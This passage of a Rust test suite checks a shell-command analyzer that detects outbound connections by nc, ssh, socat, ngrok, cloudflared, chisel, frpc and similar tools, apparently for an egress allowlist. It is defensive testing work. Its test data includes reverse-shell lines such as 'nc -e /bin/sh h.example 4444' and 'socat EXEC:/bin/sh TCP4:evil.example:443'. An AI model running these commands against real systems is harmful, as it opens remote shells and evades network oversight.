            // Port scan across a range names no single port.
            "nc -z h.example 20-30",
            "nc h.example 80,443",
            // No port operand at all: no endpoint.
            "nc h.example",
            // Proxy override.
            "nc -x proxy.example:8080 h.example 80",
            // Dynamic host or port.
            "nc $H 4444",
            "nc h.example $P",
            // Build-divergent / exec flags are refused rather than guessed.
            "nc -e /bin/sh h.example 4444",
            "nc --unknown h.example 80",
        ];
        for cmd in cases {
            assert_eq!(&tuple(cmd), &unresolved_seen(), "nc ambiguous case: {cmd}");
        }
    }

    #[test]
    fn resolves_cleartext_clients() {
        let cases: &[(&str, Facts)] = &[
            ("ftp h.example", resolved("h.example", 21)),
            ("ftp h.example 2121", resolved("h.example", 2121)),
            ("ftp -P 2121 h.example", resolved("h.example", 2121)),
            ("ftp ftp://h.example/pub", resolved("h.example", 21)),
            ("telnet h.example", resolved("h.example", 23)),
            ("telnet h.example 2323", resolved("h.example", 2323)),
            ("telnet -l root h.example", resolved("h.example", 23)),
            ("telnet -8 -E h.example", resolved("h.example", 23)),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "cleartext case: {cmd}");
        }
    }

    #[test]
    fn cleartext_clients_fail_closed_on_ambiguity() {
        let cases: &[&str] = &[
            "ftp $HOST",
            "telnet $HOST",
            // BSD ftp accepts http:// URLs, which are HTTP egress and not an
            // ftp endpoint — refused rather than reported as one.
            "ftp http://h.example/f",
            "ftp --unknown h.example",
            "telnet -Z h.example",
            "telnet h.example 20-30",
        ];
        for cmd in cases {
            assert_eq!(
                &tuple(cmd),
                &unresolved_seen(),
                "cleartext ambiguous: {cmd}"
            );
        }
    }

    /// The remote command is never re-parsed: doing so would emit egress facts
    /// as though the inner command ran locally, so a local egress allowlist
    /// would fire on a remote one.
    #[test]
    fn remote_command_is_not_reparsed_as_local() {
        let analysis = analyze_shell_command("ssh h.example \"curl https://evil.example\"");
        let egress = analysis.egress.to_cedar_json();
        assert_eq!(
            egress["ok"], false,
            "the remote command must not yield a local egress target"
        );
        assert_eq!(
            egress["host"], "",
            "no host may be extracted from a remote command string"
        );
        assert_eq!(
            tuple("ssh h.example \"curl https://evil.example\""),
            remote_exec("h.example", 22),
            "the ssh hop itself still resolves, flagged as remote exec"
        );
    }

    #[test]
    fn non_connect_commands_are_absent() {
        let cases: &[&str] = &[
            "ls",
            "echo hi",
            "curl https://h.example",
            "scp f h.example:/p",
            // ssh with no destination operand at all.
            "ssh -V",
        ];
        for cmd in cases {
            assert_eq!(&tuple(cmd), &absent(), "non-connect case: {cmd}");
        }
    }

    /// A recognized client nested in a wrapper is still observed, via the
    /// `bash -c` re-parse folded in by `ShellScan::merge`.
    #[test]
    fn nested_invocations_are_observed() {
        assert_eq!(
            tuple("bash -c 'ssh h.example'"),
            resolved("h.example", 22),
            "a wrapped ssh still resolves"
        );
        assert_eq!(
            tuple("sudo ssh h.example"),
            resolved("h.example", 22),
            "sudo is unwrapped before observation"
        );
    }

    /// An incomplete parse cannot be trusted to have even seen the client, so
    /// `client_seen` is suppressed and the dedicated fail-closed-on-parse policy
    /// covers the event instead.
    #[test]
    fn incomplete_parse_suppresses_client_seen() {
        assert_eq!(
            tuple("ssh h.example &&&"),
            absent(),
            "a syntax-error parse must not set connect_client_seen"
        );
    }

    // ─────────────────────────────────────────────────
    // recognition-only tunnel / relay clients
    // ─────────────────────────────────────────────────

    /// Every program the gate accepts, paired with an invocation that must
    /// reach the accumulator.
    ///
    /// `observe_invocation`'s fallthrough arm means a program added to
    /// [`is_connect_program`] but not to the dispatch compiles clean and is
    /// silently inert; only a witness catches that. `frps` has no witness by
    /// construction — it is the frp server and never dials — so its
    /// always-false verdict is pinned by
    /// `frp_client_dials_unless_local_only_and_the_server_never_dials` instead.
    const DISPATCH_WITNESSES: &[(&str, Option<&str>)] = &[
        ("ssh", Some("ssh bastion.example")),
        ("nc", Some("nc db.internal 5432")),
        ("ncat", Some("ncat db.internal 5432")),
        ("netcat", Some("netcat db.internal 5432")),
        ("ftp", Some("ftp files.example")),
        ("telnet", Some("telnet host.example")),
        ("tftp", Some("tftp files.example -c get file")),
        ("rsh", Some("rsh -K host.example uptime")),
        ("rlogin", Some("rlogin -K host.example")),
        ("socat", Some("socat TCP4:db.internal:5432 -")),
        ("ngrok", Some("ngrok http 80")),
        ("cloudflared", Some("cloudflared tunnel run prod")),
        (
            "chisel",
            Some("chisel client https://relay.example:8080 3000:internal:80"),
        ),
        ("autossh", Some("autossh -M 0 -N bastion.example")),
        ("frpc", Some("frpc -c frpc.toml")),
        ("frps", None),
    ];

    #[test]
    fn every_recognized_program_is_dispatched() {
        let witnessed: Vec<&str> = DISPATCH_WITNESSES.iter().map(|(prog, _)| *prog).collect();
        let gated: Vec<&str> = super::RESOLVING_PROGRAMS
            .iter()
            .chain(super::RECOGNITION_ONLY_PROGRAMS)
            .copied()
            .collect();
        assert_eq!(
            witnessed, gated,
            "every program the gate accepts needs a witness here, or it can be added to \
             `is_connect_program` and left undispatched without any test noticing"
        );

        for (prog, witness) in DISPATCH_WITNESSES {
            assert!(
                super::is_connect_program(prog),
                "`{prog}` is listed as a connect program but the gate rejects it"
            );
            let Some(cmd) = witness else { continue };
            assert!(
                tuple(cmd).7,
                "`{cmd}` set no connect fact — `{prog}` is in the gate but not the dispatch"
            );
        }
    }

    /// socat's outbound address families, in the spellings socat actually
    /// accepts. Each must be seen; none may resolve.
    #[test]
    fn socat_connect_shaped_addresses_are_seen_but_never_resolved() {
        for cmd in [
            "socat TCP:db.internal:5432 -",
            "socat TCP4:db.internal:5432 -",
            "socat TCP6:db.internal:5432 -",
            "socat TCP-CONNECT:db.internal:5432 -",
            "socat UDP:db.internal:514 -",
            "socat UDP-SENDTO:db.internal:514 -",
            "socat SCTP:db.internal:5432 -",
            "socat SSL:relay.example:443 -",
            "socat SSL-CONNECT:relay.example:443 -",
            "socat OPENSSL:relay.example:443 -",
            "socat DTLS:relay.example:443 -",
            "socat SOCKS4A:proxy.example:1080 -",
            "socat SOCKS5:proxy.example:1080 -",
            "socat PROXY:proxy.example:evil.example:443 -",
            // Listens *and* dials: the peer side still counts.
            "socat TCP-LISTEN:8080,fork TCP:internal.example:80 -",
            // The dialing address is the second operand.
            "socat EXEC:/bin/sh TCP4:evil.example:443",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "`{cmd}` must be seen as a connect client and must not resolve a destination"
            );
        }
    }

    /// The residual lane A could not close: socat matches address keywords
    /// case-insensitively, so a `command like "*TCP*:*"` rule misses `TcP4:`.
    /// Parsing the operand closes it for every spelling at once.
    #[test]
    fn socat_address_keywords_are_matched_case_insensitively() {
        for cmd in [
            "socat TcP4:evil.example:443 -",
            "socat tcp4:evil.example:443 -",
            "socat sSl-CoNnEcT:evil.example:443 -",
            "socat tcp-listen:8080,fork tcp:internal.example:80 -",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "`{cmd}` must be recognized regardless of keyword case"
            );
        }
    }

    /// An address option attached directly to the keyword puts a comma before
    /// the first colon. Reading `TCP,crnl` as the family name would miss a
    /// dialing address, so the keyword ends at whichever separator comes first.
    /// Raised as a review advisory and closed rather than deferred: it is a
    /// coverage question in a control, and the fix is two lines.
    #[test]
    fn socat_keyword_ends_at_an_attached_option() {
        for cmd in [
            "socat TCP,crnl:evil.example:443 -",
            "socat TCP4,nodelay:db.internal:5432 -",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "`{cmd}` names a peer and must be recognized"
            );
        }
        // The ordinary spelling, where the comma follows the params, is
        // unchanged — the regression this guards against.
        assert_eq!(
            tuple("socat TCP-LISTEN:8080,fork,reuseaddr -"),
            absent(),
            "options after the params must not turn a listener into a dialer"
        );
        assert_eq!(
            tuple("socat PTY,raw,echo=0 -"),
            absent(),
            "a comma with no colon at all is not an address that names a peer"
        );
    }

    /// The other lane A residual, from the other direction: a `*proxy*:*`
    /// substring rule denies a purely local serial command because an env-var
    /// prefix put a colon after `proxy`. Nothing here is a network address, so
    /// nothing is seen.
    #[test]
    fn socat_local_addresses_are_invisible() {
        for cmd in [
            "socat - /dev/ttyUSB0",
            "HTTP_PROXY=http://proxy.corp:3128 socat - /dev/ttyUSB0",
            "socat UNIX-CONNECT:/tmp/app.sock -",
            "socat ABSTRACT-CONNECT:app -",
            "socat EXEC:/bin/sh PTY",
            "socat GOPEN:/etc/hosts -",
            "socat FILE:/tmp/out,creat -",
            "socat -V",
            "socat -h",
            "socat",
        ] {
            assert_eq!(
                tuple(cmd),
                absent(),
                "`{cmd}` opens no outbound connection and must stay invisible to a fail-closed allowlist"
            );
        }
    }

    /// A listener makes no outbound connection, so it is not a client — the
    /// `nc -l 4444` rule applied to socat's address grammar.
    #[test]
    fn socat_listeners_are_not_clients() {
        for cmd in [
            "socat TCP-LISTEN:8080 -",
            "socat TCP4-LISTEN:8080,reuseaddr -",
            "socat SSL-L:8443 -",
            "socat UDP-RECVFROM:514 -",
            "socat UNIX-LISTEN:/tmp/app.sock -",
        ] {
            assert_eq!(
                tuple(cmd),
                absent(),
                "`{cmd}` is a listener and must not set connect_client_seen"
            );
        }
    }

    /// An expansion can carry a whole address, so it is refused rather than
    /// read past — the sibling parsers' `saw_dynamic_spec` discipline
    /// applied here.
    #[test]
    fn socat_dynamic_operands_are_refused() {
        assert_eq!(
            tuple("socat $TARGET -"),
            unresolved_seen(),
            "an expansion could be a connect-shaped address"
        );
    }

    /// Reverse tunnels dial outbound to establish the channel: their purpose is
    /// inbound exposure, but their mechanism is an outbound client.
    #[test]
    fn tunnel_subcommands_dial_and_other_subcommands_do_not() {
        for cmd in [
            "ngrok http 80",
            "ngrok tcp 22",
            "ngrok tls 443",
            "ngrok start --all",
            "ngrok tunnel --label edge=prod http://localhost:80",
            // The subcommand sits behind a value-taking global flag.
            "ngrok --config /etc/ngrok.yml http 80",
            "cloudflared tunnel run prod",
            "cloudflared tunnel --url http://localhost:8080",
            "cloudflared access ssh --hostname ssh.example",
            "cloudflared access tcp --hostname db.example --url localhost:5432",
            // Reaches Cloudflare's API without establishing a tunnel. Counted,
            // deliberately: it is still an outbound connection, and the
            // alternative under-counts. Pinned because it is a judgement call,
            // not an accident of the subcommand table.
            "cloudflared tunnel list",
            "cloudflared tunnel create prod",
            "chisel client https://relay.example:8080 3000:internal.example:80",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "`{cmd}` dials outbound and must be seen without resolving"
            );
        }

        for cmd in [
            "ngrok config add-authtoken TOKEN",
            "ngrok --version",
            "ngrok help",
            "cloudflared --version",
            "cloudflared service install",
            "cloudflared update",
            "chisel server -p 8080 --reverse",
            "chisel --help",
        ] {
            assert_eq!(
                tuple(cmd),
                absent(),
                "`{cmd}` opens no outbound connection and must stay invisible"
            );
        }
    }

    /// frpc's ordinary form has no subcommand — the server address lives in a
    /// config file the parser cannot read — so the verdict is inverted: it
    /// dials unless the invocation is one of the local-only forms. frps is the
    /// server and never dials.
    #[test]
    fn frp_client_dials_unless_local_only_and_the_server_never_dials() {
        for cmd in [
            "frpc -c frpc.toml",
            "frpc -c /etc/frp/frpc.ini",
            "frpc http -s relay.example:7000 -l 80 -n web",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "`{cmd}` reaches an frp server and must be seen"
            );
        }

        for cmd in [
            "frpc",
            "frpc --version",
            "frpc verify -c frpc.toml",
            "frpc status -c frpc.toml",
            "frpc reload -c frpc.toml",
            // The frp *server* binds and waits; no invocation of it dials.
            "frps -c frps.toml",
            "frps --version",
            "frps",
        ] {
            assert_eq!(
                tuple(cmd),
                absent(),
                "`{cmd}` opens no outbound connection and must stay invisible"
            );
        }
    }

    /// `autossh` is `ssh` with a supervisor, so its argv is read with ssh's
    /// grammar — including `-M`, autossh's own value-taking option, which must
    /// be peeled or its port would read as a destination. Only the host-shaped
    /// verdict is used: nothing resolves.
    #[test]
    fn autossh_reads_ssh_grammar_but_never_resolves() {
        for cmd in [
            "autossh -M 0 -N bastion.example",
            "autossh -M0 -N bastion.example",
            "autossh -M 20000 -N -L 8080:db.internal:5432 bastion.example",
            "autossh -f -M 0 user@bastion.example",
            // `-D` reaches an unbounded set of destinations; ssh's scan marks it
            // host-shaped, and here that is all that is needed.
            "autossh -M 0 -D 1080 bastion.example",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "`{cmd}` dials outbound and must be seen without resolving"
            );
        }

        for cmd in ["autossh -V", "autossh", "autossh -M 0"] {
            assert_eq!(
                tuple(cmd),
                absent(),
                "`{cmd}` names no destination — `-M`'s port must not be read as one"
            );
        }
    }

    /// The acceptance criterion, stated as a property: no argument shape drives
    /// any recognition-only arm to a resolved destination. `finish_recognition_only`
    /// takes a `bool` precisely so this cannot regress silently, but the corpus
    /// is what would catch a future arm routed to a resolving finisher.
    #[test]
    fn no_recognition_only_invocation_ever_resolves() {
        for prog in [
            "socat",
            "ngrok",
            "cloudflared",
            "chisel",
            "autossh",
            "frpc",
            "frps",
        ] {
            for args in [
                "",
                "-V",
                "--version",
                "TCP4:db.internal:5432 -",
                "tunnel run prod",
                "client https://relay.example:8080 3000:internal.example:80",
                "http 80",
                "-c config.toml",
                "-M 0 -N bastion.example",
                "-p 2222 bastion.example",
                "db.internal 5432",
                "ssh://bastion.example:2222",
                "$TARGET",
            ] {
                let cmd = format!("{prog} {args}");
                let (ok, host, port, _, is_tunnel, forward_host, forward_port, _) = tuple(&cmd);
                assert!(!ok, "`{cmd}` resolved a destination");
                assert_eq!(host, "", "`{cmd}` emitted a host");
                assert_eq!(port, 0, "`{cmd}` emitted a port");
                assert!(!is_tunnel, "`{cmd}` emitted is_tunnel");
                assert_eq!(forward_host, "", "`{cmd}` emitted a forward host");
                assert_eq!(forward_port, 0, "`{cmd}` emitted a forward port");
            }
        }
    }

    /// Recognition-only observations flow through the same wrapper unwrapping
    /// and nested re-parse as the resolving clients.
    #[test]
    fn recognition_only_clients_are_seen_through_wrappers_and_nesting() {
        for cmd in [
            "sudo socat TCP4:db.internal:5432 -",
            "bash -c \"socat TCP4:db.internal:5432 -\"",
            "env FOO=bar cloudflared tunnel run prod",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "`{cmd}` must be observed after wrapper/shell dispatch"
            );
        }
    }

    /// A command that both dials a tunnel and connects a resolvable client
    /// reaches two peers, so there is no single destination to allowlist. The
    /// recognition-only observation refuses the sibling's resolution rather
    /// than letting the nameable half stand in for the whole command.
    #[test]
    fn a_recognition_only_client_refuses_a_sibling_resolution() {
        assert_eq!(
            tuple("ssh bastion.example"),
            resolved("bastion.example", 22),
            "control: the ssh half resolves on its own"
        );
        assert_eq!(
            tuple("socat TCP4:db.internal:5432 - && ssh bastion.example"),
            unresolved_seen(),
            "the command reaches both peers, so neither may be reported as the destination"
        );
    }
}
